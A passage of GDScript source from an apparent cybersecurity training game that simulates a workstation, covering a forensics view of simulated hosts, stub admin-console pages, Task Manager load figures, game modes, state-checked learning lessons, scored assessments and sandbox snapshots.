func _forensics_images() -> Array:
	var out: Array = []
	for raw in evidence:
		var row: Dictionary = raw
		if String(row.get("kind", "")) not in ["file", "hash"]:
			continue
		out.append({"name": String(row.get("title", "")), "hash": String(row.get("detail", "")).substr(0, 32), "when": String(row.get("when", ""))})
	return out

# Read-only: this view computes what the machine already holds and never writes.
func forensics_report() -> Dictionary:
	_build_web()
	_build_forensics()
	var browser: Array = []
	for raw in web_history:
		browser.append((raw as Dictionary).duplicate(true))
	var linux: Array = []
	var ips: Array = remote_state.keys()
	ips.sort()
	for raw_ip in ips:
		var ip := String(raw_ip)
		var host := host_by_ip(ip)
		if host.is_empty():
			continue
		var shadow := remote_shadow_rows(ip)
		var keys := remote_authorized_keys(ip, String(host.get("users", ["user"])[0]) if not (host["users"] as Array).is_empty() else "user")
		linux.append({
			"ip": ip,
			"hostname": String(host.get("hostname", ip)),
			"accounts": shadow.size(),
			"hashes": shadow,
			"sudo": remote_sudoers(ip),
			"cron": remote_cron_rows(ip).size(),
			"keys": keys,
			"auth": remote_auth_lines(ip).size(),
		})
	return {
		"browser": browser,
		"usb": usb_history.duplicate(true),
		"deleted": deleted_files.duplicate(true),
		"linux": linux,
		"images": _forensics_images(),
		"read_only": true,
	}

func _add_console_pages() -> void:
	# The admin consoles are interactive in the Browser: the page here only offers the address, title and framing.
	_add_page("acme/manager/html", "acme", "/manager/html", "Tomcat Web Application Manager", "Admin console", [
		_blk_p("Apache Tomcat 10.1 manager. Deploy and manage the ACME booking application."),
	], [])
	_add_page("acme/script", "acme", "/script", "Jenkins Script Console", "Build server", [
		_blk_p("The Jenkins controller on acme-ci-01 runs Groovy from this page."),
	], [])

func web_page(key: String) -> Dictionary:
	_build_web()
	if not web_pages.has(key) and (key == "acme/manager/html" or key == "acme/script"):
		_add_console_pages()
	return web_pages.get(key, {})

func web_site(id: String) -> Dictionary:
	_build_web()
	for s in web_sites:
		if String(s["id"]) == id:
			return s
	return {}

func web_resolve(query: String) -> String:
	_build_web()
	var text := query.strip_edges().to_lower()
	text = text.replace("https://", "").replace("http://", "").trim_suffix("/")
	if text == "":
		return ""
	if web_pages.has(text):
		return text
	for site in web_sites:
		var host := String(site["url"]).to_lower()
		if text == host:
			return String(site["home"])
		if text.begins_with(host + "/"):
			var key := String(site["id"]) + "/" + text.substr(host.length() + 1)
			if web_pages.has(key):
				return key
	for key in web_pages.keys():
		if String(web_pages[key]["title"]).to_lower() == text:
			return String(key)
	return ""

# --- Shell preferences, tray state and live activity ---------------------

# Desktop: what is shown, how big, and where the user dragged it.
var desktop_icons_visible := true
var desktop_icon_size := "medium"
var icon_positions: Dictionary = {}
var file_defaults: Dictionary = {}
var clipboard := ""

# System tray reflects the simulated machine, not a fixed picture.
var vpn_connected := true
var network_connected := true
var edr_state := "Protected"
var endpoint_updating := false

# Live activity feeds Task Manager so its numbers come from the simulation.
var activity_cpu := 0.0
var activity_disk := 0.0
var activity_net := 0.0

# Every application has its own weight. Task Manager reads these per program
# instead of scaling one number by how many windows happen to be open.
const APP_LOAD := {
	"compmgmt": {"cpu": 2.6, "ram": 268.0},
	"rdp": {"cpu": 2.1, "ram": 246.0},
	"browser": {"cpu": 3.8, "ram": 940.0},
	"chat": {"cpu": 1.8, "ram": 330.0},
	"explorer": {"cpu": 1.5, "ram": 205.0},
	"logs": {"cpu": 2.3, "ram": 265.0},
	"mail": {"cpu": 2.0, "ram": 410.0},
	"netscan": {"cpu": 3.1, "ram": 175.0},
	"notes": {"cpu": 0.7, "ram": 120.0},
	"packets": {"cpu": 2.7, "ram": 235.0},
	"portal": {"cpu": 2.1, "ram": 300.0},
	"settings": {"cpu": 0.8, "ram": 140.0},
	"soc": {"cpu": 7.4, "ram": 640.0},
	"taskboard": {"cpu": 1.6, "ram": 190.0},
	"taskmgr": {"cpu": 2.4, "ram": 118.0},
	"terminal": {"cpu": 0.4, "ram": 92.0},
	"vulnscan": {"cpu": 4.6, "ram": 260.0},
	"pdf": {"cpu": 1.3, "ram": 195.0},
}
const APP_LOAD_DEFAULT := {"cpu": 1.1, "ram": 180.0}

var process_cpu: Dictionary = {}
var process_ram: Dictionary = {}
var process_activity: Dictionary = {}

const ICON_SIZES := ["small", "medium", "large"]
const DESKTOP_ICON_PX := {"small": 26, "medium": 34, "large": 46}

# The familiar shortcuts a workstation ships with. Everything else lives in
# Start, and the player can pin whatever they use most.
const DESKTOP_SHORTCUTS := [
	{"name": "This PC", "icon": "monitor", "tint": "#b6bdcb", "app": "thispc"},
	{"name": "Recycle Bin", "icon": "bin", "tint": "#b6bdcb", "app": "bin"},
	{"name": "File Explorer", "icon": "folder", "tint": "#ffc65c", "app": "explorer"},
	{"name": "Browser", "icon": "browser", "tint": "#62c8ff", "app": "browser"},
]

func desktop_shortcuts() -> Array:
	var out: Array = []
	for raw in DESKTOP_SHORTCUTS:
		var item: Dictionary = raw.duplicate()
		out.append(item)
	# The user folder follows the signed-in account, so it is not a constant.
	out.append({"name": user_name + " (user)", "icon": "user", "tint": "#ffd98a", "app": "userfolder"})
	# The desktop mirrors the Desktop folder, so a file created there shows up
	# without a separate shortcut registry.
	for node in children_of("/Desktop"):
		var file_name := String(node["name"])
		if String(node["type"]) == "folder":
			out.append({"name": file_name, "icon": "folder", "tint": "#ffc65c", "path": String(node["path"])})
		else:
			var info := FileTypes.icon(file_name)
			out.append({"name": file_name, "icon": String(info[0]), "tint": String(info[1]), "path": String(node["path"])})
	return out

func icon_px() -> int:
	return int(DESKTOP_ICON_PX.get(desktop_icon_size, 34))

func set_icon_size(size: String) -> void:
	if not ICON_SIZES.has(size):
		return
	desktop_icon_size = size
	settings_changed.emit()

func set_icons_visible(on: bool) -> void:
	desktop_icons_visible = on
	settings_changed.emit()

func icon_position(name: String, fallback: int) -> Vector2i:
	if icon_positions.has(name):
		var raw = icon_positions[name]
		if typeof(raw) == TYPE_VECTOR2I:
			return raw
		if typeof(raw) == TYPE_DICTIONARY:
			return Vector2i(int((raw as Dictionary).get("x", 0)), int((raw as Dictionary).get("y", fallback)))
	return Vector2i(0, fallback)

func set_icon_position(name: String, cell: Vector2i) -> void:
	icon_positions[name] = cell
	save_if_changed()

func file_default(ext: String) -> String:
	var key := ext.to_lower()
	if file_defaults.has(key):
		return String(file_defaults[key])
	return FileTypes.default_app(key)

func set_file_default(ext: String, app_id: String) -> void:
	var key := ext.to_lower()
	if key == "":
		return
	file_defaults[key] = app_id
	save_if_changed()
	settings_changed.emit()

func pdf_bookmark_pages(path: String) -> Array:
	var out: Array = []
	for page in pdf_bookmarks.get(path, []):
		out.append(int(page))
	out.sort()
	return out

func is_pdf_bookmarked(path: String, page: int) -> bool:
	return pdf_bookmark_pages(path).has(page)

func toggle_pdf_bookmark(path: String, page: int) -> bool:
	var pages := pdf_bookmark_pages(path)
	if pages.has(page):
		pages.erase(page)
		pdf_bookmarks[path] = pages
		return false
	pages.append(page)
	pdf_bookmarks[path] = pages
	save_if_changed()
	return true

func copy_text(text: String) -> void:
	clipboard = text

func paste_text() -> String:
	return clipboard

func tray_state() -> Dictionary:
	return {
		"vpn": vpn_connected,
		"network": network_connected,
		"edr": edr_state,
		"volume": volume,
	}

func set_vpn(on: bool) -> void:
	if vpn_connected == on:
		return
	vpn_connected = on
	push_notification("VANTA VPN", "Connected to VANTA Corporate VPN." if on else "VPN tunnel closed.", "Network")
	log_event("Network", 4002, "Information", machine_name, "The VANTA VPN tunnel " + ("came up (10.20.12.17)." if on else "closed.") + "")
	settings_changed.emit()

func set_network(on: bool) -> void:
	if network_connected == on:
		return
	network_connected = on
	push_notification("Network", "Ethernet connection restored." if on else "Network connection lost.", "Network")
	log_event("Network", 27, "Warning" if not on else "Information", machine_name, "The Ethernet adapter is " + ("connected." if on else "disconnected."))
	settings_changed.emit()

func set_edr(state: String) -> void:
	if edr_state == state:
		return
	edr_state = state
	push_notification("VANTA Endpoint Protection", state, "Security")
	log_event("EDR", 1150, "Warning" if state != "Protected" else "Information", machine_name, "Endpoint protection state changed: " + state + ".")
	settings_changed.emit()

# --- Live performance ---------------------------------------------------

# Applications and tools report what they are doing; Task Manager reads the
# accumulated figure instead of rolling its own dice.
func note_activity(cpu: float, disk: float, net: float, app_id: String = "") -> void:
	activity_cpu = minf(activity_cpu + cpu, 60.0)
	activity_disk = minf(activity_disk + disk, 100.0)
	activity_net = minf(activity_net + net, 240.0)
	if app_id != "" and APP_LOAD.has(app_id):
		process_activity[app_id] = minf(float(process_activity.get(app_id, 0.0)) + cpu, 40.0)

func tick_activity(delta: float) -> void:
	var decay := clampf(delta * 0.45, 0.0, 1.0)
	activity_cpu = maxf(activity_cpu - activity_cpu * decay - delta * 0.2, 0.0)
	activity_disk = maxf(activity_disk - activity_disk * decay - delta * 0.4, 0.0)
	activity_net = maxf(activity_net - activity_net * decay, 0.0)
	for id in process_activity.keys():
		var left := maxf(float(process_activity[id]) - float(process_activity[id]) * decay, 0.0)
		if left < 0.05:
			process_activity.erase(id)
		else:
			process_activity[id] = left
	# Each open program settles towards its own load, so a spike in one tool
	# shows up on that row and not on every row at once.
	var settle := clampf(delta * 0.9, 0.0, 1.0)
	for id in open_app_ids():
		var load := app_load(id)
		var target := float(load["cpu"]) + float(process_activity.get(id, 0.0))
		var current := float(process_cpu.get(id, target))
		process_cpu[id] = lerpf(current, target, settle)
		var ram_target := float(load["ram"])
		process_ram[id] = lerpf(float(process_ram.get(id, ram_target)), ram_target, clampf(delta, 0.0, 1.0))

func app_load(app_id: String) -> Dictionary:
	return APP_LOAD.get(app_id, APP_LOAD_DEFAULT)

func open_app_ids() -> Array:
	var out: Array = []
	if not is_inside_tree():
		return out
	var layer = get_tree().get_first_node_in_group("window_layer")
	if layer == null:
		return out
	for w in layer.get_windows():
		if is_instance_valid(w) and not out.has(String(w.app_id)):
			out.append(String(w.app_id))
	return out

func process_cpu_for(app_id: String) -> float:
	return float(process_cpu.get(app_id, float(app_load(app_id)["cpu"])))

func process_ram_for(app_id: String) -> float:
	return float(process_ram.get(app_id, float(app_load(app_id)["ram"])))

func open_window_count() -> int:
	if not is_inside_tree():
		return 0
	var layer = get_tree().get_first_node_in_group("window_layer")
	if layer == null:
		return 0
	var count := 0
	for w in layer.get_windows():
		if is_instance_valid(w):
			count += 1
	return count

func perf_cpu() -> float:
	var base := 0.0
	for p in system_processes:
		base += float(p["cpu"])
	base += 2.4 + activity_cpu
	for id in open_app_ids():
		base += process_cpu_for(id)
	return clampf(base, 2.0, 100.0)

func perf_memory() -> Dictionary:
	var total := 32.0
	# Application footprints are in megabytes, so the total is the shell plus
	# whatever the open programs actually hold.
	var app_mb := 0.0
	for id in open_app_ids():
		app_mb += process_ram_for(id)
	var used := 7.8 + app_mb / 1024.0 + float(jobs.size()) * 0.08 + float(activity_disk) * 0.01
	used = clampf(used, 4.0, total - 1.0)
	return {"used": used, "total": total, "percent": used / total * 100.0}

func perf_disk() -> float:
	return clampf(activity_disk, 0.0, 100.0)

func perf_network() -> float:
	if not network_connected:
		return 0.0
	return clampf(0.2 + activity_net, 0.0, 1000.0)

# A download lands in /Downloads and announces itself, so Browser and Mail feed
# the same file system File Explorer shows.
func download_file(name: String, content: String, source: String = "") -> String:
	var clean := name.get_file()
	if clean == "":
		return ""
	var path := "/Downloads/" + clean
	var parent := resolve("/Downloads")
	if parent.is_empty():
		return ""
	if not parent["children"].has(clean.to_lower()):
		_add_file(parent, clean, content)
	else:
		write_file(path, content)
	note_activity(1.2, 12.0, 9.0, "browser")
	files_changed.emit("/Downloads")
	push_notification("Download complete", clean + " saved to Downloads." if source == "" else clean + " from " + source + " saved to Downloads.", "Downloads")
	return path

# --- Modes ---------------------------------------------------------------
# One simulation, three ways to interact with it. A mode never changes the
# rules underneath: normal and learning resolve permissions through the same
# engine, and only sandbox deliberately removes the machine's own limits.
const GAME_MODES := ["normal", "learning", "sandbox"]
const MODE_LABEL := {"normal": "Normal", "learning": "Learning", "sandbox": "Sandbox"}
const MODE_TAGLINE := {
	"normal": "Play the engagement as it is",
	"learning": "Learn the concepts as you work",
	"sandbox": "Break anything, then reset it",
}
const MODE_DESCRIPTION := {
	"normal": "The workstation behaves exactly as its rules say. Objectives and missions give direction, and nothing explains itself unless you ask the machine.",
	"learning": "The same machine and the same rules, with a guide beside you: lessons, hints, command explanations and after-action reports when a lesson is done.",
	"sandbox": "Full administrative freedom with no mission clock. Create users, reconfigure services, build a small network, take snapshots and restore them. This mode keeps its own save so experiments cannot touch your progress.",
}

var game_mode := "normal"

func normalize_mode(raw: String) -> String:
	var mode := raw.strip_edges().to_lower()
	return mode if GAME_MODES.has(mode) else "normal"

func is_normal() -> bool:
	return game_mode == "normal"

func is_learning() -> bool:
	return game_mode == "learning"

func is_sandbox() -> bool:
	return game_mode == "sandbox"

func mode_label(raw: String = "") -> String:
	var mode := game_mode if raw == "" else normalize_mode(raw)
	return String(MODE_LABEL.get(mode, "Normal"))

func mode_tagline(raw: String = "") -> String:
	var mode := game_mode if raw == "" else normalize_mode(raw)
	return String(MODE_TAGLINE.get(mode, ""))

func mode_description(raw: String = "") -> String:
	var mode := game_mode if raw == "" else normalize_mode(raw)
	return String(MODE_DESCRIPTION.get(mode, ""))

# Each mode keeps its own save, so a sandbox experiment cannot overwrite the
# engagement the player is actually running.
func save_file_for(mode: String) -> String:
	match normalize_mode(mode):
		"learning":
			return "session.learning.save"
		"sandbox":
			return "session.sandbox.save"
	return SAVE_FILE

func save_path_for(mode: String) -> String:
	return "user://" + save_file_for(mode)

func _save_path() -> String:
	return save_path_for(game_mode)

func mode_has_save(mode: String) -> bool:
	return FileAccess.file_exists(save_path_for(normalize_mode(mode)))

# Switching modes is a deliberate act: the current session is banked first, then
# the target mode's own save is loaded (or a fresh one starts in that mode).
func enter_game_mode(raw: String) -> bool:
	var mode := normalize_mode(raw)
	if session_ready and mode == game_mode:
		return true
	if session_ready:
		save_game()
	var fallback_name := user_name if user_name != "" else "Alex Johnson"
	var fallback_role := profile_role
	game_mode = mode
	if not load_game():
		start_session({"name": fallback_name, "role": fallback_role, "mode": mode})
	mode_changed.emit(mode)
	environment_reset.emit()
	return true

# --- Learning Mode progress ---------------------------------------------
# Lessons are checked against live machine state, so finishing one means the
# player actually performed the operation, as the same account, under the same
# rules as Normal Mode.
var learning: Dictionary = {}
var launched_apps: Array = []
var process_inspected: Dictionary = {}
var failed_accounts: Array = []

func _learning_defaults() -> Dictionary:
	return {
		"lesson": "",
		"steps": {},
		"hints": {},
		"done": {},
		"reports": {},
		"intro": false,
		"assessment": "",
		"assessments": {},
	}

func learning_lessons() -> Array:
	var out: Array = []
	for raw in LearningCatalog.lessons():
		var lesson: Dictionary = raw
		var id := String(lesson["id"])
		var progress := learning_progress(id)
		out.append({
			"id": id,
			"title": String(lesson["title"]),
			"app": String(lesson["app"]),
			"minutes": int(lesson["minutes"]),
			"summary": String(lesson["summary"]),
			"learn": lesson["learn"],
			"why": String(lesson["why"]),
			"steps": lesson["steps"],
			"behind": lesson["behind"],
			"improve": lesson["improve"],
			"done_steps": progress["done"],
			"total_steps": progress["total"],
			"percent": progress["percent"],
			"complete": progress["complete"],
			"hints": progress["hints"],
		})
	return out

func learning_progress(lesson_id: String) -> Dictionary:
	var total := LearningCatalog.step_count(lesson_id)
	var done: Array = []
	var raw_steps: Dictionary = learning.get("steps", {})
	for i in range(total):
		if (raw_steps.get(lesson_id, []) as Array).has(i):
			done.append(i)
	var hints: Dictionary = learning.get("hints", {})
	var hint_total := 0
	for value in (hints.get(lesson_id, {}) as Dictionary).values():
		hint_total += int(value)
	var percent := 0
	if total > 0:
		percent = int(round(100.0 * float(done.size()) / float(total)))
	return {
		"done": done,
		"total": total,
		"percent": percent,
		"complete": total > 0 and done.size() >= total,
		"hints": hint_total,
	}

func learning_step_done(lesson_id: String, index: int) -> bool:
	var raw_steps: Dictionary = learning.get("steps", {})
	return (raw_steps.get(lesson_id, []) as Array).has(index)

func learning_active() -> String:
	var current := String(learning.get("lesson", ""))
	if current != "" and not LearningCatalog.lesson(current).is_empty():
		return current
	for raw in LearningCatalog.lessons():
		var id := String((raw as Dictionary)["id"])
		if not bool(learning_progress(id)["complete"]):
			return id
	return ""

func learning_start_lesson(lesson_id: String) -> bool:
	if LearningCatalog.lesson(lesson_id).is_empty():
		return false
	learning["lesson"] = lesson_id
	learning_capture_baseline(lesson_id)
	learning_changed.emit()
	return true

func learning_hints_for(lesson_id: String, index: int) -> Array:
	var lesson := LearningCatalog.lesson(lesson_id)
	var steps: Array = lesson.get("steps", [])
	if index < 0 or index >= steps.size():
		return []
	return (steps[index] as Dictionary).get("hints", [])

func learning_hint_level(lesson_id: String, index: int) -> int:
	var hints: Dictionary = learning.get("hints", {})
	var per_lesson: Dictionary = hints.get(lesson_id, {})
	return int(per_lesson.get(index, 0))

# Hints reveal one at a time, on request. Revealing is not failure: it is
# recorded so the after-action report can say how much help the lesson needed.
func learning_reveal_hint(lesson_id: String, index: int) -> String:
	var available := learning_hints_for(lesson_id, index)
	if available.is_empty():
		return ""
	var level := mini(learning_hint_level(lesson_id, index), available.size())
	if level >= available.size():
		return String(available[available.size() - 1])
	var hints: Dictionary = learning.get("hints", {})
	var per_lesson: Dictionary = hints.get(lesson_id, {})
	per_lesson[index] = level + 1
	hints[lesson_id] = per_lesson
	learning["hints"] = hints
	learning_changed.emit()
	return String(available[level])

func learning_intro_seen() -> bool:
	return bool(learning.get("intro", false))

func mark_learning_intro() -> void:
	learning["intro"] = true

func note_app_opened(app_id: String) -> void:
	if app_id == "":
		return
	# The alert queue is the entry point of the case: opening it is the first
	# of the four tools that have to agree before the finding is recorded.
	if app_id == "soc":
		note_case_step("alert")
		_incident_step("alert")
	launched_apps.append(app_id)
	while launched_apps.size() > 40:
		launched_apps.pop_front()

func app_was_opened(app_id: String) -> bool:
	return launched_apps.has(app_id)

func note_process_inspected(pid: int) -> void:
	process_inspected[pid] = true

func note_failed_account(account_name: String) -> void:
	if not failed_accounts.has(account_name):
		failed_accounts.append(account_name)

# The contract between content/lessons.json and this engine. tools/validate_content
# refuses a lesson whose step names a check that is not on this list, because a
# typo would otherwise produce a lesson nobody can finish.
const LEARNING_CHECK_IDS := [
	"open_task_manager",
	"inspect_sync_process",
	"end_sync_process",
	"open_computer_management",
	"reset_helpdesk_password",
	"guest_disabled",
	"endpoint_stopped",
	"endpoint_running",
	"spooler_disabled",
	"signin_standard",
	"denied_clients_write",
	"signin_analyst",
	"grant_helpdesk_acme",
	"failed_signin",
	"account_locked",
	"incident_correlated",
	"account_unlocked",
	"open_remote_desktop",
	"remote_signed_in",
	"remote_signed_out",
]

func learning_check(check_id: String) -> bool:
	match check_id:
		"open_task_manager":
			return app_was_opened("taskmgr")
		"inspect_sync_process":
			return bool(process_inspected.get(2964, false))
		"end_sync_process":
			return ended_processes.has(2964)
		"open_computer_management":
			return app_was_opened("compmgmt")
		"reset_helpdesk_password":
			var helpdesk := account_by_name("helpdesk")
			return not helpdesk.is_empty() and String(helpdesk.get("password", "")) != "Helpdesk#1"
		"guest_disabled":
			var guest := account_by_name("Guest")
			return not guest.is_empty() and not bool(guest.get("enabled", true))
		"endpoint_stopped":
			return not service_by_name("VantaEDR").is_empty() and not service_running("VantaEDR")
		"endpoint_running":
			return service_running("VantaEDR")
		"spooler_disabled":
			return String(service_by_name("Spooler").get("start", "")) == "Disabled"
		"signin_standard":
			return session_user() == "svc_backup"
		"denied_clients_write":
			return denied_paths.has("/Documents/Clients")
		"signin_analyst":
			return session_user() == username
		"grant_helpdesk_acme":
			for raw in folder_acl(client_folder()):
				var entry: Dictionary = raw
				if String(entry.get("principal", "")) == "helpdesk" and String(entry.get("level", "")) == "Modify" and not bool(entry.get("inherited", true)):
					return true
			return false
		"failed_signin":
			return failed_accounts.has("svc_backup")
		"account_locked":
			return account_locked("svc_backup")
		"incident_correlated":
			for raw in correlation_incidents():
				if String((raw as Dictionary).get("id", "")) == "bruteforce":
					return true
			return false
		"account_unlocked":
			return not account_locked("svc_backup") and failed_accounts.has("svc_backup")
		"open_remote_desktop":
			return app_was_opened("rdp")
		"remote_signed_in":
			return not remote_sessions.is_empty()
		"remote_signed_out":
			return remote_sessions.is_empty()
	return false

# Each lesson advances one step at a time, so an action that satisfies a later
# step cannot skip the one before it.
func learning_sync() -> void:
	if not is_learning():
		return
	var active := String(learning.get("lesson", ""))
	if active != "":
		learning_step_mark(active, learning_current_step(active))
	var changed := false
	for raw in LearningCatalog.lessons():
		var lesson: Dictionary = raw
		var id := String(lesson["id"])
		if bool(learning_progress(id)["complete"]):
			continue
		var steps: Array = lesson.get("steps", [])
		var raw_steps: Dictionary = learning.get("steps", {})
		var done: Array = raw_steps.get(id, [])
		for i in range(steps.size()):
			if done.has(i):
				continue
			if not learning_check(String((steps[i] as Dictionary).get("check", ""))):
				break
			done.append(i)
			changed = true
		raw_steps[id] = done
		learning["steps"] = raw_steps
		if done.size() >= steps.size() and not (learning.get("done", {}) as Dictionary).has(id):
			var reports: Dictionary = learning.get("done", {})
			reports[id] = sim_long_stamp()
			learning["done"] = reports
			_learning_after_action(id)
			changed = true
	if changed:
		learning_changed.emit()

func _learning_after_action(lesson_id: String) -> void:
	# Completion closes an assessment attempt before the report is written, so
	# the after-action shows the score the attempt actually earned.
	if String(learning.get("assessment", "")) == lesson_id:
		learning_finish_assessment()
	var lesson := LearningCatalog.lesson(lesson_id)
	var progress := learning_progress(lesson_id)
	var notes: Array = []
	if int(progress["hints"]) == 0:
		notes.append("You finished without hints. Try the next lesson and only reveal a hint when a specific question stops you.")
	elif int(progress["hints"]) <= 2:
		notes.append("You used " + str(int(progress["hints"])) + " hint(s), which is a reasonable amount of help for a first pass.")
	else:
		notes.append("You used " + str(int(progress["hints"])) + " hints. Re-read the step details before the next attempt; the concepts repeat across lessons.")
	if denial_count > 0:
		notes.append("The machine refused " + str(denial_count) + " operation(s) while you worked. Denials are information: they name the missing right and the object.")
	else:
		notes.append("No permission denials were recorded. In a real environment least privilege means you should expect some.")
	var reports: Dictionary = learning.get("reports", {})
	reports[lesson_id] = {
		"at": sim_long_stamp(),
		"title": String(lesson["title"]),
		"summary": String(lesson["summary"]),
		"steps": (lesson.get("steps", []) as Array).size(),
		"hints": int(progress["hints"]),
		"denials": denial_count,
		"behind": lesson["behind"],
		"improve": lesson["improve"],
		"notes": notes,
	}
	learning["reports"] = reports
	push_notification("Lesson complete · " + String(lesson["title"]), "Open the Learning Guide for the after-action report.", "Learning")

# --- Assessment mode -----------------------------------------------------
# Learning Mode ships with its guide. An assessment is the same lesson with the
# guide switched off: no step detail, no hints, and a score at the end. The
# machine rules are identical; only the help is withdrawn.
func learning_assessment_active() -> bool:
	return String(learning.get("assessment", "")) != ""

func learning_assessment_lesson() -> String:
	return String(learning.get("assessment", ""))

func learning_start_assessment(lesson_id: String) -> bool:
	if LearningCatalog.lesson(lesson_id).is_empty():
		return false
	learning_capture_baseline(lesson_id)
	learning["assessment"] = lesson_id
	learning["lesson"] = lesson_id
	var steps: Dictionary = learning.get("steps", {})
	steps.erase(lesson_id)
	learning["steps"] = steps
	var hints: Dictionary = learning.get("hints", {})
	hints.erase(lesson_id)
	learning["hints"] = hints
	learning_step_marks.erase(lesson_id)
	learning_changed.emit()
	save_if_changed()
	push_notification("Assessment started", "The guide is closed for this attempt. Finish the steps from memory; the score is recorded when the last one lands.", "Learning")
	return true

func learning_cancel_assessment() -> void:
	if not learning_assessment_active():
		return
	learning["assessment"] = ""
	learning_changed.emit()
	save_if_changed()

func learning_assessment_result(lesson_id: String) -> Dictionary:
	var all: Dictionary = learning.get("assessments", {})
	var raw = all.get(lesson_id, {})
	return raw if typeof(raw) == TYPE_DICTIONARY else {}

func learning_finish_assessment() -> Dictionary:
	var id := String(learning.get("assessment", ""))
	if id == "":
		return {}
	var progress := learning_progress(id)
	var total := int(progress["total"])
	var done := (progress["done"] as Array).size()
	var score := 0
	if total > 0:
		score = int(round(100.0 * float(done) / float(total)))
	var prior := learning_assessment_result(id)
	var attempts := int(prior.get("attempts", 0)) + 1
	var best := maxi(int(prior.get("best", 0)), score)
	var all: Dictionary = learning.get("assessments", {})
	all[id] = {"best": best, "last": score, "attempts": attempts, "when": sim_long_stamp(), "hints": 0}
	learning["assessments"] = all
	learning["assessment"] = ""
	learning_changed.emit()
	save_if_changed()
	var lesson := LearningCatalog.lesson(id)
	push_notification("Assessment scored · " + String(lesson.get("title", "lesson")), "%d%% (%d of %d steps). Best so far %d%% after %d attempt(s)." % [score, done, total, best, attempts], "Learning")
	return {"lesson": id, "score": score, "best": best, "attempts": attempts, "steps": total, "done": done, "perfect": score >= 100}

func learning_report(lesson_id: String) -> Dictionary:
	var raw = (learning.get("reports", {}) as Dictionary).get(lesson_id, {})
	if typeof(raw) != TYPE_DICTIONARY:
		return {}
	return raw

func learning_overall() -> Dictionary:
	var done := 0
	var steps := 0
	var total_steps := 0
	for raw in LearningCatalog.lessons():
		var id := String((raw as Dictionary)["id"])
		var progress := learning_progress(id)
		total_steps += int(progress["total"])
		steps += (progress["done"] as Array).size()
		if bool(progress["complete"]):
			done += 1
	return {"lessons_done": done, "lessons": LearningCatalog.lessons().size(), "steps": steps, "total_steps": total_steps}

# --- Lesson baselines ----------------------------------------------------
# A lesson captures the machine the moment it begins. Trying the lesson again
# rewinds only that machine state and that lesson's steps: it grants nothing the
# player did not already have, and earlier lessons and their reports survive.
const LESSON_BASE_DIR := "user://lesson_baselines"
var learning_step_marks: Dictionary = {}

func _ensure_lesson_base_dir() -> void:
	if not DirAccess.dir_exists_absolute(LESSON_BASE_DIR):
		DirAccess.make_dir_recursive_absolute(LESSON_BASE_DIR)

func learning_baseline_path(lesson_id: String) -> String:
	return LESSON_BASE_DIR + "/" + lesson_id.strip_edges() + ".save"

func learning_has_baseline(lesson_id: String) -> bool:
	return lesson_id.strip_edges() != "" and FileAccess.file_exists(learning_baseline_path(lesson_id))

# Captured once per lesson, before the player changes anything for it. Resuming
# an older save may not have one; the first visit then becomes the baseline.
func learning_capture_baseline(lesson_id: String) -> bool:
	if not is_learning() or lesson_id.strip_edges() == "":
		return false
	if learning_has_baseline(lesson_id):
		return true
	_ensure_lesson_base_dir()
	var data := _payload()
	data["baseline_meta"] = {
		"lesson": lesson_id,
		"created": sim_long_stamp(),
	}
	var f := FileAccess.open(learning_baseline_path(lesson_id), FileAccess.WRITE)
	if f == null:
		return false
	f.store_string(var_to_str(data))
	f.close()
	return true

func learning_current_step(lesson_id: String) -> int:
	var steps: Array = LearningCatalog.lesson(lesson_id).get("steps", [])
	var raw_steps: Dictionary = learning.get("steps", {})
	var done: Array = raw_steps.get(lesson_id, [])
	for i in range(steps.size()):
		if not done.has(i):
			return i
	return -1

# Idle time is measured on the simulated clock, so it follows the shift rather
# than wall time. A changed step resets the mark.
func learning_step_mark(lesson_id: String, index: int) -> void:
	if lesson_id == "" or index < 0:
		return
	var entry: Dictionary = learning_step_marks.get(lesson_id, {})
	if not entry.is_empty() and int(entry.get("index", -1)) == index:
		return
	learning_step_marks[lesson_id] = {"index": index, "minute": int(shift_minutes)}

func learning_step_idle_minutes(lesson_id: String) -> int:
	var entry: Dictionary = learning_step_marks.get(lesson_id, {})
	if entry.is_empty():
		return 0
	return maxi(0, int(shift_minutes) - int(entry.get("minute", 0)))

func learning_restart(lesson_id: String) -> bool:
	if not is_learning() or not learning_has_baseline(lesson_id):
		return false
	var data := _read_snapshot(learning_baseline_path(lesson_id))
	if data.is_empty():
		return false
	var keep_learning: Dictionary = learning.duplicate(true)
	var profile: Dictionary = data["profile"] if typeof(data.get("profile")) == TYPE_DICTIONARY else {}
	_reset_session()
	_apply_profile(profile)
	game_mode = "learning"
	_build_session_defaults()
	_apply_saved(data)
	session_ready = true
	learning = keep_learning
	var steps: Dictionary = learning.get("steps", {})
	steps.erase(lesson_id)
	learning["steps"] = steps
	var hints: Dictionary = learning.get("hints", {})
	hints.erase(lesson_id)
	learning["hints"] = hints
	learning["lesson"] = lesson_id
	learning_step_marks.erase(lesson_id)
	_last_saved = ""
	user_role = career_title()
	_after_session()
	learning_changed.emit()
	mode_changed.emit(game_mode)
	environment_reset.emit()
	push_notification("Lesson restarted", "The machine is back to how it was when this lesson began.", "Learning")
	return true

# --- Sandbox snapshots ---------------------------------------------------
const SNAPSHOT_DIR := "user://snapshots"

func _ensure_snapshot_dir() -> void:
	if not DirAccess.dir_exists_absolute(SNAPSHOT_DIR):
		DirAccess.make_dir_recursive_absolute(SNAPSHOT_DIR)

func sandbox_snapshots() -> Array:
	_ensure_snapshot_dir()
	var dir := DirAccess.open(SNAPSHOT_DIR)
	if dir == null:
		return []
	var out: Array = []
	for file in dir.get_files():
		if not String(file).ends_with(".save"):
			continue
		var path := SNAPSHOT_DIR + "/" + String(file)
		var data := _read_snapshot(path)
		if data.is_empty():
			continue
		var meta: Dictionary = data.get("snapshot_meta", {}) if typeof(data.get("snapshot_meta")) == TYPE_DICTIONARY else {}
		out.append({
			"id": String(meta.get("id", String(file).get_basename())),
			"label": String(meta.get("label", "Snapshot")),
			"created": String(meta.get("created", "")),
			"saved_at": String(data.get("saved_at", "")),
			"size": FileAccess.get_file_as_bytes(path).size(),
		})
	out.sort_custom(func(a, b): return String(a["created"]) > String(b["created"]))
	return out

func _read_snapshot(path: String) -> Dictionary:
	if not FileAccess.file_exists(path):
		return {}
	var f := FileAccess.open(path, FileAccess.READ)
	if f == null:
		return {}
	var parsed = str_to_var(f.get_as_text())
	f.close()
	if typeof(parsed) != TYPE_DICTIONARY:
		return {}
	var data: Dictionary = parsed
	# Snapshots and lesson baselines follow the same rule as the session save: an
	# older file is upgraded, a newer one is refused.
	var version := int(data.get("version", 0))
	if version < SAVE_MIN_VERSION or version > SAVE_VERSION:
